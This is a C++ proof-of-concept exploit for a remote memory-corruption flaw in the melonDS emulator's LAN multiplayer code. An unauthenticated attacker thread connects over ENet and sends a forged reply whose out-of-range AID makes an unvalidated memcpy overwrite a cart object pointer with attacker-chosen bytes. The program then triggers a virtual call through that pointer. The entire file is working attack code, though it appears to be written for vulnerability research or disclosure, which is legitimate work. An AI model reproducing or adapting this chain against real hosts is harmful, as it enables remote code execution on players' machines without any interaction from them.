// Exploit chain demonstration: RIND-2026-001 over REAL ENet sockets.
//
// The victim runs the real LAN session host (LAN::StartHost -> enet host on
// port 7064) with the real Wifi state attached. The attacker connects over
// actual network sockets - the same code path an internet peer takes when
// the victim's port is forwarded - with no authentication: ENet connect
// plus the 1-byte Cmd_PlayerConnect notice, then a single forged MP reply.
//
// LAN::RecvReplies (src/net/LAN.cpp:1075-1076) then executes:
//     u32 aid = header->Type >> 16;                    // unvalidated, from wire
//     memcpy(&packets[(aid-1)*1024], &data[24], len);  // len <= 1024, attacker bytes
//
// with packets = Wifi::MPClientReplies (u8[15*1024]). aid = 16 aims the copy
// exactly at NDSCartSlot.Cart (Wifi+15608 = MPClientReplies+15360+248), a
// unique_ptr to a virtual-dispatched object the engine calls through during
// cart operations. The attacker's payload bytes BECOME the pointer.
//
// Result: remote, no-interaction, chosen-value write of a host code pointer
// through the real network stack, followed by the engine's real virtual
// dispatch faulting at the attacker-chosen address.

#include <signal.h>
#include <ucontext.h>

#define private public
#include "NDS.h"
#undef private
#include "net/LAN.h"

#include <cstdio>
#include <cstring>
#include <thread>

using namespace melonDS;
using namespace melonDS::Platform;

static void segv_handler(int, siginfo_t* info, void* ctx)
{
    auto* uc = (ucontext_t*)ctx;
    unsigned long pc = (unsigned long)uc->uc_mcontext->__ss.__pc;
    dprintf(2, "\n[RIP] fault at %p, instruction pointer was %lx\n", info->si_addr, pc);
    dprintf(2, "[RIP] the engine's cart virtual dispatch dereferenced the attacker's value\n");
    _exit(139);
}

int main()
{
    setvbuf(stdout, nullptr, _IONBF, 0);
    NDS* nds = new NDS();
    auto& wifi = nds->Wifi;

    struct sigaction sa {};
    sa.sa_sigaction = segv_handler;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, nullptr);
    sigaction(SIGBUS, &sa, nullptr);

    printf("== rindless: remote write-what-where over real ENet sockets ==\n\n");
    printf("[*] victim: hosting LAN session on 127.0.0.1:7064 (real enet host)\n");

    // victim side: the real LAN object as the MP interface, hosting a session
    MPInterface::Set(MPInterface_LAN);
    auto& lan = static_cast<LAN&>(MPInterface::Get());
    if (!lan.StartHost("victim", 4)) { printf("StartHost failed\n"); return 1; }
    lan.Begin(0);                    // victim is the MP host, connected
    wifi.MPClientMask = 0;           // no replies pending yet

    void* cart_before = nds->NDSCartSlot.GetCart();
    printf("[*] pre-attack: NDSCartSlot.Cart = %p\n\n", cart_before);

    // ---- attacker thread: real enet client over real sockets ----
    std::thread attacker([]() {
        std::this_thread::sleep_for(std::chrono::milliseconds(200));

        ENetHost* client = enet_host_create(nullptr, 1, 2, 0, 0);
        if (!client) { dprintf(2, "attacker: host create failed\n"); return; }

        ENetAddress addr;
        enet_address_set_host(&addr, "127.0.0.1");
        addr.port = 7064;
        ENetPeer* peer = enet_host_connect(client, &addr, 2, 0);
        if (!peer) { dprintf(2, "attacker: connect failed\n"); return; }

        ENetEvent event;
        if (enet_host_service(client, &event, 3000) <= 0 ||
            event.type != ENET_EVENT_TYPE_CONNECT)
        { dprintf(2, "attacker: no connect\n"); return; }
        dprintf(2, "[ATTACKER] connected (enet handshake complete - no auth required)\n");

        // 1-byte Cmd_PlayerConnect on the command channel - the only
        // "handshake" the session requires, no credentials of any kind
        u8 connect_cmd = 0x04;       // Cmd_PlayerConnect
        ENetPacket* cp = enet_packet_create(&connect_cmd, 1, ENET_PACKET_FLAG_RELIABLE);
        enet_peer_send(event.peer, 0 /* Chan_Cmd */, cp);
        enet_host_flush(client);
        std::this_thread::sleep_for(std::chrono::milliseconds(100));

        // forged MP reply on the data channel:
        //   Type = 2 | (16 << 16)  -> aid 16 -> destination MPClientReplies+15360
        //   Length = 1024          -> capped copy of 1024 attacker bytes
        //   payload[248..255]      -> lands exactly on NDSCartSlot.Cart
        u8 pkt[24 + 1024];
        MPPacketHeader* h = (MPPacketHeader*)pkt;
        h->Magic = 0x4946494E;               // NIFI
        h->SenderID = 1;                     // the id the host assigned us
        h->Type = 2 | (16u << 16);           // reply type, forged AID 16
        h->Length = 1024;
        h->Timestamp = 1000000;
        memset(pkt + 24, 0x41, 1024);        // attacker-chosen payload
        u64 cart_val = 0x4141414141414141ULL;
        memcpy(pkt + 24 + 248, &cart_val, 8);// the qword that becomes Cart

        ENetPacket* rp = enet_packet_create(pkt, sizeof(pkt), ENET_PACKET_FLAG_UNSEQUENCED);
        enet_peer_send(event.peer, 1 /* Chan_MP */, rp);
        enet_host_flush(client);
        dprintf(2, "[ATTACKER] forged reply sent: Type=2|(16<<16) Length=1024\n");
    });

    // ---- victim side: the real MP host reply loop (Wifi::ProcessTX pattern) ----
    // An active multiplayer game runs this every CMD frame; the hostile peer's
    // reply is processed by the real LAN::RecvReplies.
    u64 ts = 1000000;
    for (int i = 0; i < 200; i++)
    {
        lan.Process();   // the real per-frame path: services the enet socket
        lan.RecvReplies(0, wifi.MPClientReplies, ts, 0xFFFF);
        void* cart_now = nds->NDSCartSlot.GetCart();
        if (cart_now && cart_now != (void*)0)
        {
            u64 raw; memcpy(&raw, (u8*)&nds->NDSCartSlot.Cart, 8);
            if (raw == 0x4141414141414141ULL)
            {
                printf("\n[CORRUPTED] NDSCartSlot.Cart = %p - attacker bytes from the wire\n",
                       cart_now);
                break;
            }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(25));
    }
    attacker.join();

    void* cart_after = nds->NDSCartSlot.GetCart();
    if (!cart_after)
    {
        printf("no corruption observed - not vulnerable via this path\n");
        return 0;
    }

    printf("[*] triggering the engine's real cart virtual dispatch "
           "(GetCart()->Checksum(), NDSCart.cpp call-site pattern)...\n");
    fflush(stdout);

    volatile u32 t = nds->NDSCartSlot.GetCart()->Checksum();
    (void)t;
    printf("call site survived\n");
    return 0;
}
